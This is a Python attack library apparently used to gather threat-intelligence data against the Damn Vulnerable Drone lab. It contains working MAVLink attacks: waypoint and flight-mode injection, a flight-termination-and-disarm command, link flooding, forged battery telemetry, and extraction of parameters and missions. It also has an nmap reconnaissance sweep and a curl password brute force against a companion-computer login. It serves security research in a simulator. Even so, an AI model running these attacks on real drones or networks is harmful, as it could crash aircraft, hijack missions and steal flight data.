#!/usr/bin/env python3
"""
DVD attack primitives for CTI data collection (runs INSIDE the attacker container, 10.13.0.240).

Each attack reproduces the action of the corresponding Damn Vulnerable Drone wiki page, but talks
directly to the companion computer's mavlink-routerd (tcp:10.13.0.3:5760, reachable from the attacker
on the simulator network) instead of a local MAVProxy (the wiki scripts assume 127.0.0.1:14550).
The attacker uses MAVLink system id 255 because DVD's FC trusts SYSID_MYGCS = 255 and MAVLink 2
signing is off.

usage: attack_lib.py <attack> [--duration S] [--rate HZ]
prints one JSON line per action: {"t": unix_time, "attack": ..., "event": ..., ...}
"""
import argparse
import json
import subprocess
import sys
import time

import os

ROUTER = os.environ.get("ATT_ROUTER", "tcp:10.13.0.3:5760")     # the attacker's CURRENT belief of the endpoint
CC_WEB = os.environ.get("ATT_WEB", "http://10.13.0.3:3000/login")   # endpoint learned in recon (or default)
COPTER_MODES = {"LAND": 9, "RTL": 6, "LOITER": 5, "GUIDED": 4, "AUTO": 3}


def emit(attack, event, **kw):
    print(json.dumps({"t": time.time(), "attack": attack, "event": event, **kw}), flush=True)


def mav(attack):
    """Connect and lock onto the autopilot's heartbeat (sysid 1, a real autopilot type).
    The router also forwards GCS/MAVProxy heartbeats, so the first heartbeat is not necessarily the FC."""
    from pymavlink import mavutil
    try:
        m = mavutil.mavlink_connection(ROUTER, source_system=255, source_component=190, retries=2)
    except Exception as e:
        emit(attack, "connected", ok=False, error=repr(e)[:120])
        raise
    hb, t_end = None, time.time() + 15
    while time.time() < t_end:
        x = m.recv_match(type="HEARTBEAT", blocking=True, timeout=1)
        if x is not None and x.get_srcSystem() == 1 and x.autopilot != mavutil.mavlink.MAV_AUTOPILOT_INVALID:
            hb = x
            break
    if hb is not None:
        m.target_system, m.target_component = 1, hb.get_srcComponent()
    emit(attack, "connected", ok=hb is not None, target=m.target_system,
         armed=bool(hb.base_mode & 128) if hb else None, custom_mode=hb.custom_mode if hb else None,
         mav_type=hb.type if hb else None)
    if hb is None:
        raise RuntimeError("no autopilot heartbeat")
    return m, mavutil


# ----------------------------------------------------------------------------- reconnaissance
def recon_scan(a, dur, rate):
    """Drone/CC/GCS discovery (wiki: Drone Discovery, Companion Computer Discovery): host + port scan."""
    """ATT_SCAN=full additionally sweeps all TCP ports of the CC (an attacker whose endpoint went stale)."""
    emit(a, "start")
    cmds = [["nmap", "-n", "-sS", "-T4", "--top-ports", "251", "-oG", "-", "10.13.0.0/24"],
            ["nmap", "-n", "-sS", "-sV", "--version-light", "-T4", "-p", "22,554,3000,5760,5762,5763,8000",
             "-oG", "-", "10.13.0.2-5"]]
    if os.environ.get("ATT_SCAN") == "full":
        cmds.append(["nmap", "-n", "-sS", "-T5", "--min-rate", "5000", "-p", "1-65535", "-oG", "-", "10.13.0.3"])
    open_ports = {}
    for cmd in cmds:
        try:
            r = subprocess.run(cmd, capture_output=True, text=True, timeout=max(60, 2 * dur))
            out = r.stdout
        except subprocess.TimeoutExpired as e:
            out = (e.stdout or b"").decode() if isinstance(e.stdout, bytes) else (e.stdout or "")
            emit(a, "nmap_timeout", cmd=" ".join(cmd[:5]))
        for line in out.splitlines():
            if "Ports:" in line:
                host = line.split()[1]
                ports = [int(p.split("/")[0]) for p in line.split("Ports:")[1].split(",") if "/open/" in p]
                open_ports.setdefault(host, set()).update(ports)
    emit(a, "end", open_ports={h: sorted(p) for h, p in open_ports.items()})


def mavlink_fingerprint(a, dur, rate):
    """Protocol fingerprinting: connect to the router and read the MAVLink stream (passive after connect)."""
    m, mu = mav(a)
    emit(a, "start")
    t_end, types = time.time() + dur, {}
    while time.time() < t_end:
        msg = m.recv_match(blocking=True, timeout=1)
        if msg:
            types[msg.get_type()] = types.get(msg.get_type(), 0) + 1
    emit(a, "end", msg_types=len(types))


# ----------------------------------------------------------------------------- credential access
def cc_bruteforce(a, dur, rate):
    """Companion Computer Web UI login brute force (wiki), password list from rockyou-style top list."""
    """ATT_WORDLIST=dvd adds drone-themed guesses (incl. the DVD default); generic lists do not contain it,
    so success / failure is a real outcome of the attacker's resources, not a script flag."""
    words = ["123456", "password", "admin", "12345678", "qwerty", "drone", "letmein", "dvd", "root",
             "toor", "changeme", "admin123", "pass", "1234", "uav", "companion", "pi", "raspberry"]
    if os.environ.get("ATT_WORDLIST") == "dvd":
        words = words[:9] + ["ardupilot", "mavlink", "cyberdrone", "skydrone"] + words[9:]
    emit(a, "start")
    t_end, n, found = time.time() + dur, 0, None
    while time.time() < t_end and found is None:
        for w in words:
            r = subprocess.run(["curl", "-s", "-m", "3", "-o", "/dev/null", "-w", "%{http_code} %{redirect_url}",
                                "-d", f"username=admin&password={w}", CC_WEB], capture_output=True, text=True)
            n += 1
            code, _, loc = r.stdout.partition(" ")
            if code in ("301", "302", "303") and "login" not in loc:
                found = w
                break
            time.sleep(1.0 / rate)
            if time.time() >= t_end:
                break
    emit(a, "end", attempts=n, success=found is not None)


# ----------------------------------------------------------------------------- exfiltration
def param_extract(a, dur, rate):
    m, mu = mav(a)
    emit(a, "start")
    m.mav.param_request_list_send(m.target_system, m.target_component)
    t_end, n, names = time.time() + dur, 0, set()
    while time.time() < t_end:
        x = m.recv_match(type="PARAM_VALUE", blocking=True, timeout=1)
        if x:
            n += 1
            names.add(x.param_id)
    emit(a, "end", params=n, has_batt=any(k.startswith("BATT") for k in names),
         has_fs=any(k.startswith("FS_") for k in names), has_term=any("TERM" in k for k in names))


def mission_extract(a, dur, rate):
    m, mu = mav(a)
    emit(a, "start")
    got = 0
    t_end = time.time() + dur
    while time.time() < t_end:
        m.mav.mission_request_list_send(m.target_system, m.target_component)
        cnt = m.recv_match(type="MISSION_COUNT", blocking=True, timeout=3)
        if cnt:
            for i in range(min(cnt.count, 80)):
                m.mav.mission_request_int_send(m.target_system, m.target_component, i)
                if m.recv_match(type=["MISSION_ITEM_INT", "MISSION_ITEM"], blocking=True, timeout=1):
                    got += 1
            m.mav.mission_ack_send(m.target_system, m.target_component, 0)
        time.sleep(max(1.0, 5.0 / rate))
    emit(a, "end", items=got)


# ----------------------------------------------------------------------------- injection
def waypoint_inject(a, dur, rate):
    """Waypoint Injection (wiki): overwrite the mission with attacker waypoints."""
    m, mu = mav(a)
    emit(a, "start")
    wps = [(37.2420, -115.7975, 20), (37.2430, -115.7990, 20), (37.2440, -115.8000, 20)]
    m.mav.mission_count_send(m.target_system, m.target_component, len(wps))
    t_end, sent = time.time() + dur, 0
    while time.time() < t_end and sent < len(wps):
        req = m.recv_match(type=["MISSION_REQUEST", "MISSION_REQUEST_INT"], blocking=True, timeout=2)
        if req is None:
            continue
        lat, lon, alt = wps[req.seq]
        m.mav.mission_item_int_send(m.target_system, m.target_component, req.seq,
                                    mu.mavlink.MAV_FRAME_GLOBAL_RELATIVE_ALT_INT, mu.mavlink.MAV_CMD_NAV_WAYPOINT,
                                    0, 1, 0, 0, 0, 0, int(lat * 1e7), int(lon * 1e7), alt)
        sent += 1
    ack = m.recv_match(type="MISSION_ACK", blocking=True, timeout=3)
    emit(a, "end", items_sent=sent, ack=getattr(ack, "type", None))


def mode_inject(a, dur, rate):
    """Flight Mode Injection (wiki): force LAND / RTL repeatedly."""
    m, mu = mav(a)
    emit(a, "start")
    modes = ["LAND", "RTL", "LOITER"]
    t_end, i = time.time() + dur, 0
    while time.time() < t_end:
        mode = modes[i % len(modes)]
        m.mav.set_mode_send(m.target_system, mu.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED, COPTER_MODES[mode])
        emit(a, "set_mode", mode=mode)
        i += 1
        time.sleep(max(2.0, 1.0 / rate))
    emit(a, "end", injections=i)


def flight_termination(a, dur, rate):
    """Flight Termination (wiki): MAV_CMD_DO_FLIGHTTERMINATION, then forced disarm."""
    m, mu = mav(a)
    emit(a, "start")
    m.mav.command_long_send(m.target_system, m.target_component, mu.mavlink.MAV_CMD_DO_FLIGHTTERMINATION,
                            0, 1, 0, 0, 0, 0, 0, 0)
    ack1 = m.recv_match(type="COMMAND_ACK", blocking=True, timeout=3)
    m.mav.command_long_send(m.target_system, m.target_component, mu.mavlink.MAV_CMD_COMPONENT_ARM_DISARM,
                            0, 0, 21196, 0, 0, 0, 0, 0)
    ack2 = m.recv_match(type="COMMAND_ACK", blocking=True, timeout=3)
    emit(a, "end", ack_term=getattr(ack1, "result", None), ack_disarm=getattr(ack2, "result", None))
    time.sleep(max(0, dur - 6))


def link_flood(a, dur, rate):
    """Communication Link Flooding (wiki): high-rate MAVLink traffic at the router."""
    m, mu = mav(a)
    emit(a, "start")
    t_end, n = time.time() + dur, 0
    while time.time() < t_end:
        m.mav.heartbeat_send(mu.mavlink.MAV_TYPE_GCS, mu.mavlink.MAV_AUTOPILOT_INVALID, 0, 0, 0)
        m.mav.param_request_read_send(m.target_system, m.target_component, b"SYSID_MYGCS", -1)
        n += 2
        time.sleep(1.0 / rate)
    emit(a, "end", msgs=n)


def battery_spoof(a, dur, rate):
    """Battery Spoofing (wiki): forged SYS_STATUS / BATTERY_STATUS claiming sysid 1 (shown on the GCS)."""
    from pymavlink import mavutil as mu
    m = mu.mavlink_connection(ROUTER, source_system=1, source_component=1)
    emit(a, "start")
    t_end, n = time.time() + dur, 0
    while time.time() < t_end:
        m.mav.sys_status_send(0, 0, 0, 500, 9500, 1000, 3, 0, 0, 0, 0, 0, 0)
        m.mav.battery_status_send(0, mu.mavlink.MAV_BATTERY_FUNCTION_ALL, mu.mavlink.MAV_BATTERY_TYPE_LIPO,
                                  32767, [9500] + [65535] * 9, 1000, -1, -1, 3)
        n += 2
        time.sleep(1.0 / rate)
    emit(a, "end", msgs=n)


ATTACKS = {
    "recon_scan": (recon_scan, 1.0), "mavlink_fingerprint": (mavlink_fingerprint, 1.0),
    "cc_bruteforce": (cc_bruteforce, 4.0), "param_extract": (param_extract, 1.0),
    "mission_extract": (mission_extract, 1.0), "waypoint_inject": (waypoint_inject, 1.0),
    "mode_inject": (mode_inject, 0.5), "flight_termination": (flight_termination, 1.0),
    "link_flood": (link_flood, 200.0), "battery_spoof": (battery_spoof, 5.0),
}

if __name__ == "__main__":
    p = argparse.ArgumentParser()
    p.add_argument("attack", choices=sorted(ATTACKS))
    p.add_argument("--duration", type=float, default=40)
    p.add_argument("--rate", type=float, default=None)
    x = p.parse_args()
    fn, default_rate = ATTACKS[x.attack]
    try:
        fn(x.attack, x.duration, x.rate or default_rate)
    except Exception as e:  # keep the collector running; the failure is recorded in the run log
        emit(x.attack, "error", error=repr(e))
        sys.exit(1)
